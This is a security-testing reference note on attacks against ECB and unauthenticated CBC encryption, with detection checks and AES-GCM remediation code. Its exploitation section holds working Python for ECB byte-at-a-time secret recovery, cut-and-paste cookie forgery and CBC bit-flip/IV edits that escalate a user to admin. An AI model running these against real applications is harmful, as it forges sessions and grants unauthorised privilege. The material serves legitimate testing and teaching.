# ECB-and-CBC-Mode-Attacks

Block ciphers are only as strong as the mode wrapping them, and the two modes applications reach for most — ECB and unauthenticated CBC — leak plaintext structure, permit blocks to be cut and pasted, and let an attacker rewrite plaintext they cannot even read.

> [!warning] Authorised use only
> Every technique here mints ciphertext the application will accept as its own. A cut-and-paste cookie or a bit-flipped IV produces a session the target's logs attribute to a real user, and a chosen-plaintext oracle can extract an appended secret in a few thousand requests. Run these only against systems you have written authorisation to test, agree request volumes in advance, and log every forged artefact so it can be revoked at engagement close.

---

## Overview

AES encrypts exactly 16 bytes at a time; the legacy ciphers still found behind old tokens — DES, 3DES, Blowfish — encrypt 8, which is why an 8-byte-aligned token is as interesting as a 16-byte-aligned one. Turning a fixed-width block cipher into a cipher for arbitrary-length data requires a *mode of operation*, and the choice of mode determines almost everything about the security of the result.

**ECB** (Electronic Codebook) encrypts each block independently: `C[i] = E_K(P[i])`. Identical plaintext blocks therefore produce identical ciphertext blocks. That single property leaks structure — the "ECB penguin" image is the canonical illustration — and, more usefully for a tester, it makes ciphertext blocks *interchangeable*: a block encrypted in one position can be pasted into another. Where the attacker also controls a prefix, it yields byte-at-a-time recovery of any secret concatenated after their input. Zoom shipped exactly this mistake, recorded as `CVE-2020-11500`: "Zoom Client for Meetings through 4.6.9 uses the ECB mode of AES for video and audio encryption" (published 3 April 2020, CVSS v3.1 7.5 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`).

**CBC** (Cipher Block Chaining) fixes the pattern leak by XORing each plaintext block with the previous ciphertext block before encryption, seeded by an IV. It does not, however, provide *integrity*. Because decryption is `P[i] = D_K(C[i]) XOR C[i-1]`, flipping a bit in `C[i-1]` flips the same bit in `P[i]`. An attacker who knows the plaintext layout — and in a cookie such as `user=guest;a=0;` they always do — can rewrite arbitrary bytes of it while destroying only the preceding block. When the target sits in block 0, they flip the **IV** instead and destroy nothing at all.

Both flaws share one root cause: **encryption without authentication**. AEAD modes (AES-GCM, ChaCha20-Poly1305) or encrypt-then-MAC eliminate them outright. This note covers the attacks; [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] covers the third member of the family, where an error signal turns unauthenticated CBC into full decryption.

---

## How It Works

### ECB: determinism is the vulnerability

```text
C[i] = E_K(P[i])          each block, independently, no chaining, no IV
```

Because the mapping from plaintext block to ciphertext block is a fixed lookup under one key, repetition passes straight through the cipher:

```text
plaintext blocks :  [ AAAA ][ AAAA ][ BBBB ][ AAAA ]
ECB ciphertext   :  [  X   ][  X   ][  Y   ][  X   ]
                       ^^      ^^              ^^     identical in, identical out
```

That is the whole content of the "ECB penguin": a bitmap of flat colour regions encrypted block by block still shows the penguin's outline, because each run of identical pixels becomes the same run of identical ciphertext.

Three consequences follow immediately:

1. **Pattern leakage.** Repeated aligned plaintext produces repeated ciphertext. Any 16-byte run that appears twice is visible in the ciphertext.
2. **Block reordering and cut-and-paste.** Blocks carry no positional binding, so C2 can be moved to position 4, or replaced with a block harvested from a different message encrypted under the same key.
3. **Chosen-plaintext secret recovery.** If the application encrypts `attacker_input || SECRET`, the attacker can align the boundary so exactly one unknown byte falls at the end of a block, then brute-force that byte by comparison — 256 queries per byte, at most.

### CBC: malleability is the vulnerability

```text
encrypt:  C[0] = E_K(P[0] XOR IV)        C[i] = E_K(P[i] XOR C[i-1])
decrypt:  P[0] = D_K(C[0]) XOR IV        P[i] = D_K(C[i]) XOR C[i-1]
```

Because `C[i-1]` enters the plaintext by XOR, the attacker's edit to `C[i-1]` transfers bit-for-bit into `P[i]`:

```text
to change P[i][k] from byte X to byte Y:
    C'[i-1][k] = C[i-1][k] XOR X XOR Y
```

The cost is that `P[i-1]` becomes 16 bytes of unpredictable garbage, because `D_K(C'[i-1])` is now the decryption of an unrelated block. That cost vanishes for block 0, where the "previous block" is the IV — an attacker-visible, usually attacker-supplied value with no ciphertext of its own to corrupt.

### IV misuse

Four separate mistakes get lumped together under "IV problems":

| Mistake | Effect |
| --- | --- |
| **IV sent with the ciphertext, unauthenticated** | Normal and correct — *provided* the IV is covered by a MAC. If it is not, block 0 is freely rewritable. |
| **Fixed / all-zero IV** | CBC becomes deterministic: identical plaintexts yield identical ciphertexts, restoring ECB's pattern leak at block granularity and enabling equality-testing and replay. |
| **Predictable IV (counter, timestamp, previous ciphertext block)** | Enables chosen-plaintext distinguishing attacks; historically the basis of the BEAST class against TLS 1.0. |
| **Nonce reuse in a stream mode (CTR, GCM, ChaCha20)** | Catastrophic, and worse than in CBC: `C1 XOR C2 = P1 XOR P2`, so one known plaintext reveals the other outright, and for GCM the authentication key itself becomes recoverable. |

---

## Finding It

Triage a suspicious token in this order.

```bash
# 1. Decode and measure. A multiple of 16 (or 8) is a block cipher; a multiple of neither is a stream cipher, a hash, or an encoding.
python3 - <<'PY'
import base64
tok = "PASTE_TOKEN_HERE"
raw = base64.b64decode(tok + "=" * (-len(tok) % 4))
print(len(raw), "bytes")
print("16-aligned:", len(raw) % 16 == 0, " 8-aligned:", len(raw) % 8 == 0)
blocks = [raw[i:i+16].hex() for i in range(0, len(raw), 16)]
print(*blocks, sep="\n")
print("repeated blocks:", len(blocks) - len(set(blocks)))
PY
```

| Observation | Conclusion |
| --- | --- |
| Repeated 16-byte ciphertext blocks | ECB, or CBC with a fixed IV and a repeated *plaintext prefix*. Feed a long repeated string to disambiguate. |
| Same input, same output, every time | Deterministic — fixed IV or ECB. Look for replay and equality-testing issues too. |
| Same input, different output, and one block longer than expected | Random IV prepended. Good: block 0 is editable through it. |
| Token length grows by exactly 16 when your input grows by one byte at some threshold | Block size confirmed at 16, and the position of the jump reveals how much fixed data follows your input. |
| Editing a byte changes application behaviour instead of returning an error | **No integrity check.** Bit-flipping is live. |
| Any edit returns an identical generic error | A MAC or AEAD tag is present; this class is closed — pivot to key handling or logic. |

**The ECB tell.** Do not conclude "no ECB" from the absence of repeats in the natural plaintext; alignment matters. Submitting `GET /admin HTTP/1.1\n` followed by runs of `A` demonstrates the point exactly:

```text
16 x 'A' -> 3 blocks, 0 repeat(s)
32 x 'A' -> 4 blocks, 0 repeat(s)
48 x 'A' -> 5 blocks, 1 repeat(s)
64 x 'A' -> 6 blocks, 2 repeat(s)
```

The 20-byte prefix pushes the `A` run out of alignment, so 32 identical bytes are not enough to guarantee two identical *blocks*. Always send at least `3 × blocksize` of a repeated character.

**In source review**, grep for the mode constants and for a fixed IV. See [[Source-to-Sink-Taint-Tracing]] for the surrounding method.

```bash
grep -rniE 'AES/ECB|MODE_ECB|modes\.ECB|CipherMode\.ECB|aes-[0-9]+-ecb|ECB_MODE' .
grep -rniE 'AES/CBC/(PKCS5|PKCS7|NO)Padding|MODE_CBC|modes\.CBC|aes-[0-9]+-cbc' .
grep -rniE 'IvParameterSpec\(\s*new byte\[|IV\s*=\s*(b?["\x27]0{8,}|bytes\(1[68]\))|iv\s*=\s*Buffer\.alloc' .
```

In Java, `Cipher.getInstance("AES")` silently means `AES/ECB/PKCS5Padding` — a default that has shipped in a great deal of production code.

---

## Exploitation

Every value below was produced with `KEY = 000102030405060708090a0b0c0d0e0f` and verified by decryption.

### 1. ECB cut-and-paste: promoting yourself to admin

The target builds a profile cookie as `ECB(AES, "email=" + email + "&uid=10&role=user")`, stripping `&` and `=` from the email.

```python
# VULNERABLE: ECB, and the attacker controls a field before the privilege field
def profile_for(email):
    email = email.replace('&', '').replace('=', '')
    return f"email={email}&uid=10&role=user".encode()
```

**Step 1 — manufacture a block containing only `admin` plus valid padding.** `email=` is 6 bytes, so 10 filler bytes complete block 0; `admin` then starts block 1 and is followed by eleven `0x0b` bytes so the block is byte-identical to a correctly padded final block:

```text
email  : 'AAAAAAAAAAadmin' + '\x0b' * 11              (26 chars)
plain  : b'email=AAAAAAAAAAadmin\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b&uid=10&role=user'
  C0: b1798172cca0cd37b6570abee0a5c840        <- "email=AAAAAAAAAA"
  C1: f4f0de65a2d1deef1ffea25e937067c9        <- "admin" + 0x0b x11   *** steal this ***
  C2: 6a7801582cefce31eff29dc841f4faff
  C3: 0462584a67918fe97a3abacb77befb3c
```

**Step 2 — align so that `role=` ends exactly on a block boundary.** `email=` (6) + email + `&uid=10&role=` (13) must be a multiple of 16, so the email must be 13 characters:

```text
email  : 'foo@bar12.com'                              (13 chars)
plain  : b'email=foo@bar12.com&uid=10&role=user'      (36 bytes)
  C0: 316e993c302f44ab85aa1dbccc3d0afc
  C1: 8f70e310d0518416432df85da4ebb60e        <- ends with "...&role="
  C2: 021a4a609f401e7e8c30cb1ef7ce46d3        <- "user" + padding
```

**Step 3 — splice.** Replace C2 with the stolen C1:

```text
forged: 316e993c302f44ab85aa1dbccc3d0afc
        8f70e310d0518416432df85da4ebb60e
        f4f0de65a2d1deef1ffea25e937067c9
decrypts to: b'email=foo@bar12.com&uid=10&role=admin'
```

No key, no oracle, three requests.

### 2. ECB byte-at-a-time secret recovery

When the endpoint returns `ECB(AES, attacker_input || SECRET)` — a "generate my API blob" feature, an encrypted redirect, a debug echo — the appended secret falls out entirely.

```python
# attack: recover SECRET from an ECB(input || SECRET) oracle
def recover(oracle, BS=16):
    base = len(oracle(b''))
    for n in range(1, 2 * BS + 1):                    # find block size and secret length
        if len(oracle(b'A' * n)) > base:
            BS, SLEN = len(oracle(b'A' * n)) - base, base - n
            break
    known = b''
    for _ in range(SLEN):
        pad = b'A' * (BS - 1 - (len(known) % BS))     # push one unknown byte to a boundary
        blk = (len(pad) + len(known)) // BS
        target = oracle(pad)[blk * BS:(blk + 1) * BS]
        for g in range(256):
            if oracle(pad + known + bytes([g]))[blk * BS:(blk + 1) * BS] == target:
                known += bytes([g])
                break
        else:
            break
    return known
```

Real run against a secret the script never sees:

```text
64 x 'A' -> blocks: 6 distinct: 3               <- ECB confirmed (3 identical blocks)
block size = 16; length jumped at n=15; secret len = 17
recovered      : b'AdminToken=s3cr3t'
requests used  : ~2176
```

The length jump at `n = 15` is itself information: `len(oracle(b'')) = 32`, so the secret is `32 − 15 = 17` bytes, known before a single byte is guessed.

**When an unknown prefix sits in front of your input.** The loop above assumes the oracle encrypts `attacker_input || SECRET`. The harder and more realistic variant is `RANDOM_PREFIX || attacker_input || SECRET`, where the prefix is session-specific, of unknown length, and not a multiple of the block size. Two measurements taken before the main loop reduce it to the easy case:

1. **Find where your input starts.** Encrypt two inputs differing only in their first byte — `b'A'` and `b'B'` — and compare the outputs block by block. The first block that differs is the block your input begins in; every block to its left is fixed overhead you can skip.
2. **Find the filler that closes that block.** Submit `b'A' * n + b'X' * (2 * BS)` for `n = 0, 1, …, BS-1` and stop at the smallest `n` that produces two *adjacent identical* ciphertext blocks. Those two blocks can only be identical once your `X` run is block-aligned, so that `n` is exactly the filler needed. The prefix length is then `first_differing_block * BS + (BS - n) % BS`.

From there, prepend the `n`-byte filler to every oracle query and offset `blk` by the number of whole prefix blocks; the byte-at-a-time loop is otherwise unchanged. If step 2 never yields adjacent identical blocks for any `n`, the mode is not ECB after all.

### 3. CBC bit-flipping through the previous ciphertext block

Cookie plaintext, exactly two blocks:

```text
P0: "sid=9f2c1a4b8e7d"          P1: ";user=guest;a=0;"
IV: 7b3f1a5c9e2d48610fa4c7b8d5e69201
C0: d8a2331bfe79325d06357ee1bf338541
C1: 921aee10d409f68a19ec0536cc076892
C2: d9f5b351453ff5e23dd2163867261391      (padding block)
```

Targets in P1: `guest` at offset 6, and `0` at offset 14. Both are edited through **C0**:

```python
have, want = b'guest', b'admin'
c0 = bytearray(C0)
for k in range(5):
    c0[6 + k] ^= have[k] ^ want[k]        # 'g'^'a', 'u'^'d', 'e'^'m', 's'^'i', 't'^'n'
c0[14] ^= ord('0') ^ ord('1')             # 0x30 ^ 0x31 = 0x01
```

```text
C0  = d8a2331bfe79325d06357ee1bf338541
C0' = d8a2331bfe79344c0e2f64e1bf338441
decrypts to: b'\xe9\x02\xb2O\x84\xb1Q\xff\xb70\x1a\x14\xa1I\x94\x83' + b';user=admin;a=1;'
```

Block 0 is destroyed, which is why this works only when the application tolerates a corrupted `sid` — parses named fields and ignores unknowns, or does not read `sid` on this code path. That constraint is what makes the IV variant so much more useful.

The edit generalises into a helper that takes an *absolute plaintext offset* rather than a block index. Because CBC treats the IV as "block −1", the same function also covers the IV case in section 4: with the IV prepended to the blob, `flip_pos` simply lands inside it.

```python
# cbc_bitflip.py - rewrite plaintext byte `pos` from `cur` to `target`
# by editing the byte one block earlier in the (IV || ciphertext) blob.
def cbc_bitflip(blob: bytearray, pos: int, cur: int, target: int, bs: int = 16) -> bytearray:
    flip_pos = pos - bs               # one block to the left; inside the IV for block 0
    blob[flip_pos] ^= cur ^ target
    return blob

blob = bytearray(IV + C0 + C1)        # pos is an offset into IV || ciphertext
for k, (have, want) in enumerate(zip(b'guest', b'admin')):
    cbc_bitflip(blob, 16 + 16 + 6 + k, have, want)   # +16 for the IV, +16 for block 0
cbc_bitflip(blob, 16 + 16 + 14, ord('0'), ord('1'))
```

Two invariants make this reliable, and both are worth checking before firing: you must **know** the plaintext byte you are replacing — guessing `cur` wrong yields a different wrong character rather than an error, so the request simply fails in a confusing way — and you must be able to afford losing the preceding block.

### 4. CBC IV manipulation — surgical, no collateral

Put the target in block 0 and edit the IV instead. Plaintext `user=guest;a=0;.`:

```text
idx:  0  1  2  3  4  5  6  7  8  9 10 11 12 13 14 15
chr:  u  s  e  r  =  g  u  e  s  t  ;  a  =  0  ;  .

IV  = 7b3f1a5c9e2d48610fa4c7b8d5e69201
C0  = df6461b96833d36d6f7a7f9da5d9e853
```

XOR `guest`→`admin` at offsets 5–9 and `0`→`1` at offset 13, in the IV only:

```text
IV' = 7b3f1a5c9e2b596915bec7b8d5e79201
decrypts to: b'user=admin;a=1;.'
```

Nothing is corrupted. If the IV rides in the cookie — as it almost always does — this is a one-request privilege escalation.

### 5. IV reuse

**CBC with a fixed IV** collapses to deterministic encryption:

```text
enc("amount=0000100;t")  ->  C0 = 73de99b49b275b5ee22a46416c11569a
enc("amount=0000100;t")  ->  C0 = 73de99b49b275b5ee22a46416c11569a   (identical)
enc("amount=9999999;t")  ->  C0 = 5514d7685e0da426173696e5e887b6db
```

That is enough to fingerprint values without decrypting them: build a dictionary of ciphertexts for guessable plaintexts and match. It also makes replay trivially detectable-by-the-attacker and undetectable-by-the-defender.

**Stream modes are far worse.** With AES-CTR and a reused nonce, the same keystream encrypts both messages, so the ciphertexts XOR to the plaintexts:

```text
P1 = "transfer 000100 to acct 55512"
P2 = "transfer 999999 to acct 99999"
C1 = b2d35a59f4e93ef04f7fb15290f8e859072933f4f6a3c03e7c4e88d257
C2 = b2d35a59f4e93ef04f76b85b98f1e159072933f4f6a3c03e704284da5c
                     ^^^^^^^^^^^^^^^                  ^^^^^^^^^^
C1 XOR C2 == P1 XOR P2          -> True
P1 XOR (C1 XOR C2)              -> b'transfer 999999 to acct 99999'
```

Note the ciphertexts are byte-identical wherever the plaintexts are — visible above at both ends. Under AES-GCM the same nonce reuse additionally leaks the authentication subkey, letting an attacker forge tags; that is why GCM's 96-bit nonce must come from a counter or a CSPRNG and never be reused under one key.

---

## Impact

| Aspect | Consequence |
| --- | --- |
| Confidentiality (ECB) | Structure leaks without any attack; with a chosen-plaintext oracle, appended secrets are recovered in full at ~128 requests per byte. |
| Confidentiality (CBC, fixed IV) | Equality of plaintexts is observable, enabling dictionary matching of guessable values and replay correlation. |
| Confidentiality (CTR/GCM nonce reuse) | Total for the affected pair — one known plaintext reveals the other; for GCM the auth key is additionally at risk. |
| Integrity | Complete for both ECB (cut-and-paste, reorder, duplicate, drop blocks) and CBC (arbitrary bit edits in any block the attacker is willing to pay for). |
| Authorisation | Direct privilege escalation wherever role, tier, quota, price or user ID sits in the encrypted blob — one request via the IV, no oracle needed. |
| Availability | Minor, but corrupted blocks can wedge a parser or fill error logs. |
| Prerequisites | ECB, or CBC without integrity. No key material, no privileged position, and — unlike a padding oracle — usually only a handful of requests. |
| Detectability | Low. A cut-and-paste or IV flip is one well-formed request; there is no burst of failures to alert on. |

---

## Detection

Unlike a padding oracle, these attacks are quiet. Detection therefore leans on *state consistency* rather than request volume.

**Detect ECB in your own outputs.** A five-line check over any token your application emits, runnable in CI:

```python
# ci_check.py — fail the build if any issued token contains repeated cipher blocks
def has_repeated_blocks(raw: bytes, bs: int = 16) -> bool:
    blocks = [raw[i:i + bs] for i in range(0, len(raw), bs)]
    return len(blocks) != len(set(blocks))

def deterministic(encrypt, sample: bytes) -> bool:
    return encrypt(sample) == encrypt(sample)     # True means fixed IV or ECB — a defect
```

Feed `b'A' * 64` through every encryption helper. Three identical blocks out means ECB; identical output across two calls means a fixed IV.

**Detect exploitation at runtime.** The signals are structural, not statistical:

- **Corrupted-block canary.** Include a fixed, known field in block 0 (a version tag, a magic value). CBC bit-flipping through `C0` destroys it, so a decrypt whose block 0 fails the magic check is a bit-flip attempt. Log it as a security event and return the same generic error you always return.
- **Structural validation after decrypt.** Reject any decrypted payload containing non-printable bytes, duplicate keys, or fields outside the schema. Log each rejection with source and endpoint.
- **Impossible state transitions.** A session whose `role` changes from `user` to `admin` without an intervening authorisation event is the ground truth for a successful forgery, whatever the cryptographic route. Alert on it in the application's audit trail, not in the crypto layer.
- **Token-shape anomalies.** Length that is not the expected number of blocks, an IV that repeats across users, or a ciphertext block seen previously under a different account — all cheap to record as a hash and match.
- **Repeated ciphertext blocks in inbound tokens.** A client submitting a token containing a block also seen in a *different* user's token is performing cut-and-paste.

```bash
# Cheap log-side check: record a hash of each submitted token's block list, look for shared blocks
awk -F'auth=' '/auth=/{split($2,a,";"); print $1, a[1]}' /var/log/app/access.log \
  | python3 -c '
import sys, base64, collections
seen = collections.defaultdict(set)
for line in sys.stdin:
    src, tok = line.rsplit(None, 1)
    try: raw = base64.b64decode(tok.strip() + "==")
    except Exception: continue
    for i in range(0, len(raw), 16):
        seen[raw[i:i+16]].add(src)
for blk, srcs in seen.items():
    if len(srcs) > 1:
        print("shared block", blk.hex(), "across", len(srcs), "sources")'
```

**Code review is the highest-yield detection.** Any of the following is a finding on sight, before any exploit is written:

- `Cipher.getInstance("AES")` or an explicit `AES/ECB/*` in Java.
- `MODE_ECB`, `modes.ECB()`, `CipherMode.ECB`, `aes-256-ecb`.
- A hard-coded or all-zero IV, or an IV derived from a counter, username, or timestamp.
- `modes.CBC` with no accompanying `Mac`, `hmac`, `Poly1305` or `AESGCM` in the same file.
- A nonce for CTR/GCM that is not from `os.urandom` / `crypto.randomBytes` / `SecureRandom` / a monotonic counter.

See [[Java-Sink-Taxonomy]], [[PHP-Sink-Taxonomy]], [[DotNet-Sink-Taxonomy]], [[Node-JS-Sink-Taxonomy]] and [[Python-Sink-Taxonomy]] for the exact call shapes per language, and [[Static-Analysis-Rule-Authoring]] for turning them into enforced rules.

---

## Remediation

**Primary fix — authenticated encryption with a fresh nonce.** This closes ECB pattern leakage, CBC malleability, IV manipulation *and* the padding oracle in one change.

```java
// VULNERABLE: Java's "AES" alias is AES/ECB/PKCS5Padding
Cipher c = Cipher.getInstance("AES");                    // VULNERABLE: ECB
c.init(Cipher.ENCRYPT_MODE, key);
byte[] cookie = c.doFinal(payload);

// VULNERABLE: CBC with a fixed IV and no integrity check
Cipher c2 = Cipher.getInstance("AES/CBC/PKCS5Padding");  // VULNERABLE: malleable
c2.init(Cipher.ENCRYPT_MODE, key, new IvParameterSpec(new byte[16]));  // VULNERABLE: zero IV
```

```java
// SECURE: AES-GCM, 96-bit random nonce, 128-bit tag, context bound as AAD
public byte[] seal(byte[] key, byte[] plaintext, byte[] aad) throws GeneralSecurityException {
    byte[] nonce = new byte[12];
    SecureRandom.getInstanceStrong().nextBytes(nonce);   // never reuse under one key
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key, "AES"),
           new GCMParameterSpec(128, nonce));
    c.updateAAD(aad);                                    // e.g. "session-cookie-v1|" + userId
    byte[] ct = c.doFinal(plaintext);
    return ByteBuffer.allocate(nonce.length + ct.length).put(nonce).put(ct).array();
}
// Decryption throws AEADBadTagException on ANY modification — one failure mode, no oracle.
```

```python
# SECURE: Python
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM, ChaCha20Poly1305

def seal(key: bytes, plaintext: bytes, aad: bytes) -> bytes:
    nonce = os.urandom(12)
    return nonce + AESGCM(key).encrypt(nonce, plaintext, aad)

def open_(key: bytes, blob: bytes, aad: bytes) -> bytes:
    return AESGCM(key).decrypt(blob[:12], blob[12:], aad)   # InvalidTag on tampering
```

```javascript
// SECURE: Node.js — AES-256-GCM; the auth tag must be stored and supplied on decrypt
const crypto = require('crypto');

function seal(key, plaintext, aad) {
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', key, iv);
  c.setAAD(aad);
  const ct = Buffer.concat([c.update(plaintext), c.final()]);
  return Buffer.concat([iv, c.getAuthTag(), ct]);          // 12 + 16 + n
}

function open_(key, blob, aad) {
  const d = crypto.createDecipheriv('aes-256-gcm', key, blob.subarray(0, 12));
  d.setAAD(aad);
  d.setAuthTag(blob.subarray(12, 28));
  return Buffer.concat([d.update(blob.subarray(28)), d.final()]);  // throws on tampering
}
```

```csharp
// SECURE: .NET 8 or later — the tag size argument became mandatory in .NET 8;
// on .NET 6/7 the single-argument `new AesGcm(key)` constructor applies.
using var aes = new AesGcm(key, tagSizeInBytes: 16);
byte[] nonce = RandomNumberGenerator.GetBytes(AesGcm.NonceByteSizes.MaxSize);  // 12
byte[] ct = new byte[plaintext.Length];
byte[] tag = new byte[16];
aes.Encrypt(nonce, plaintext, ct, tag, associatedData);
// Decrypt throws AuthenticationTagMismatchException on any modification.
```

**Nonce discipline for GCM.** A 96-bit nonce may be random (safe up to roughly 2³² messages per key) or a strict monotonic counter, but must never repeat under one key. Repeating it breaks confidentiality *and* forgeability. Rotate keys on a message-count budget, not only on a calendar.

**Where AEAD is unavailable — encrypt-then-MAC.**

- Compute the MAC over `IV || ciphertext`, never over the plaintext.
- Verify it in constant time (`hash_equals`, `hmac.compare_digest`, `MessageDigest.isEqual`, `crypto.timingSafeEqual`, `CryptographicOperations.FixedTimeEquals`) **before** invoking the cipher.
- Use separate encryption and MAC keys, derived from one master key with HKDF.
- Return one indistinguishable error for every failure. See [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] for why this matters.

**Prefer a sealed-token library over any of the above.** `IDataProtector` (ASP.NET Core), `django.core.signing`, `ActiveSupport::MessageEncryptor` (Rails), `cryptography.fernet.Fernet` (Python), `crypto/cipher.NewGCM` (Go), `libsodium` `crypto_secretbox` — all get the mode, nonce, integrity and key separation right by default.

**The structural fix.** Ask whether client-side state is needed at all. An opaque, high-entropy session identifier that indexes server-side state has no plaintext to leak, no blocks to shuffle and no bits to flip. See [[Session-Management-Vulnerabilities]] and [[Weak-Randomness-and-Token-Prediction]] for getting that identifier right.

**Non-fixes.** Compressing before encrypting (adds a CRIME-style side channel). Adding a checksum inside the plaintext (forged along with everything else, and under ECB the checksum block is just another block to paste). Base64-wrapping the token twice. Switching ECB → CBC without adding integrity. Keeping the IV secret — CBC's IV is not a secret, it is a nonce, and treating it as a key is a different bug.

---

## References

- [NIST SP 800-38A — Recommendation for Block Cipher Modes of Operation: Methods and Techniques](https://csrc.nist.gov/pubs/sp/800/38/a/final) (NIST) — the formal definitions of ECB, CBC, CFB, OFB and CTR, including the IV requirements.
- [NIST SP 800-38D — Recommendation for Block Cipher Modes of Operation: Galois/Counter Mode (GCM) and GMAC](https://csrc.nist.gov/pubs/sp/800/38/d/final) (NIST) — the uniqueness requirement for the GCM IV.
- [RFC 5652 §6.3 — Cryptographic Message Syntax](https://datatracker.ietf.org/doc/html/rfc5652#section-6.3) (IETF) — the PKCS#7 padding used throughout.
- [NVD — CVE-2020-11500](https://nvd.nist.gov/vuln/detail/CVE-2020-11500) — AES-ECB for Zoom video and audio, with a single shared key per meeting.
- [OWASP Web Security Testing Guide — Testing for Weak Encryption](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/09-Testing_for_Weak_Cryptography/04-Testing_for_Weak_Encryption)
- [OWASP Cheat Sheet Series — Cryptographic Storage](https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html)
- [Java Cryptography Architecture — Standard Algorithm Names](https://docs.oracle.com/en/java/javase/21/docs/specs/security/standard-names.html) — the reference confirming that the `"AES"` transformation defaults to ECB.

---

## Related

- [[Crypto-and-Configuration/Cryptographic-Flaws/Padding-Oracle-Attacks|Padding Oracle Attacks]] — the third attack on unauthenticated CBC, turning an error signal into full decryption and forgery.
- [[Crypto-and-Configuration/Cryptographic-Flaws/Hash-Length-Extension-Attacks|Hash Length Extension Attacks]] — forging the integrity tag when one exists but is built as `hash(secret || message)`.
- [[Weak-Randomness-and-Token-Prediction]] — predictable IVs, nonces and session identifiers, the flaw that survives switching to AEAD.
- [[Cryptographic-Vulnerabilities]] — the application-layer crypto catalogue this note expands on.
- [[ASP-NET-ViewState-Attacks]] — a production example of a client-held encrypted blob carrying authorisation state.
- [[Session-Management-Vulnerabilities]] — why a malleable session cookie is account takeover rather than an information leak.
- [[Cookie-Attributes]] — the transport-level controls that limit, but never remove, the value of a forged cookie.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the other class where a trusted opaque blob from the client becomes code execution.
- [[Java-Sink-Taxonomy]] — where `Cipher.getInstance("AES")` and its ECB default are catalogued for review.
- [[Source-to-Sink-Taint-Tracing]] — the white-box method for tracing a mode constant to the value it protects.
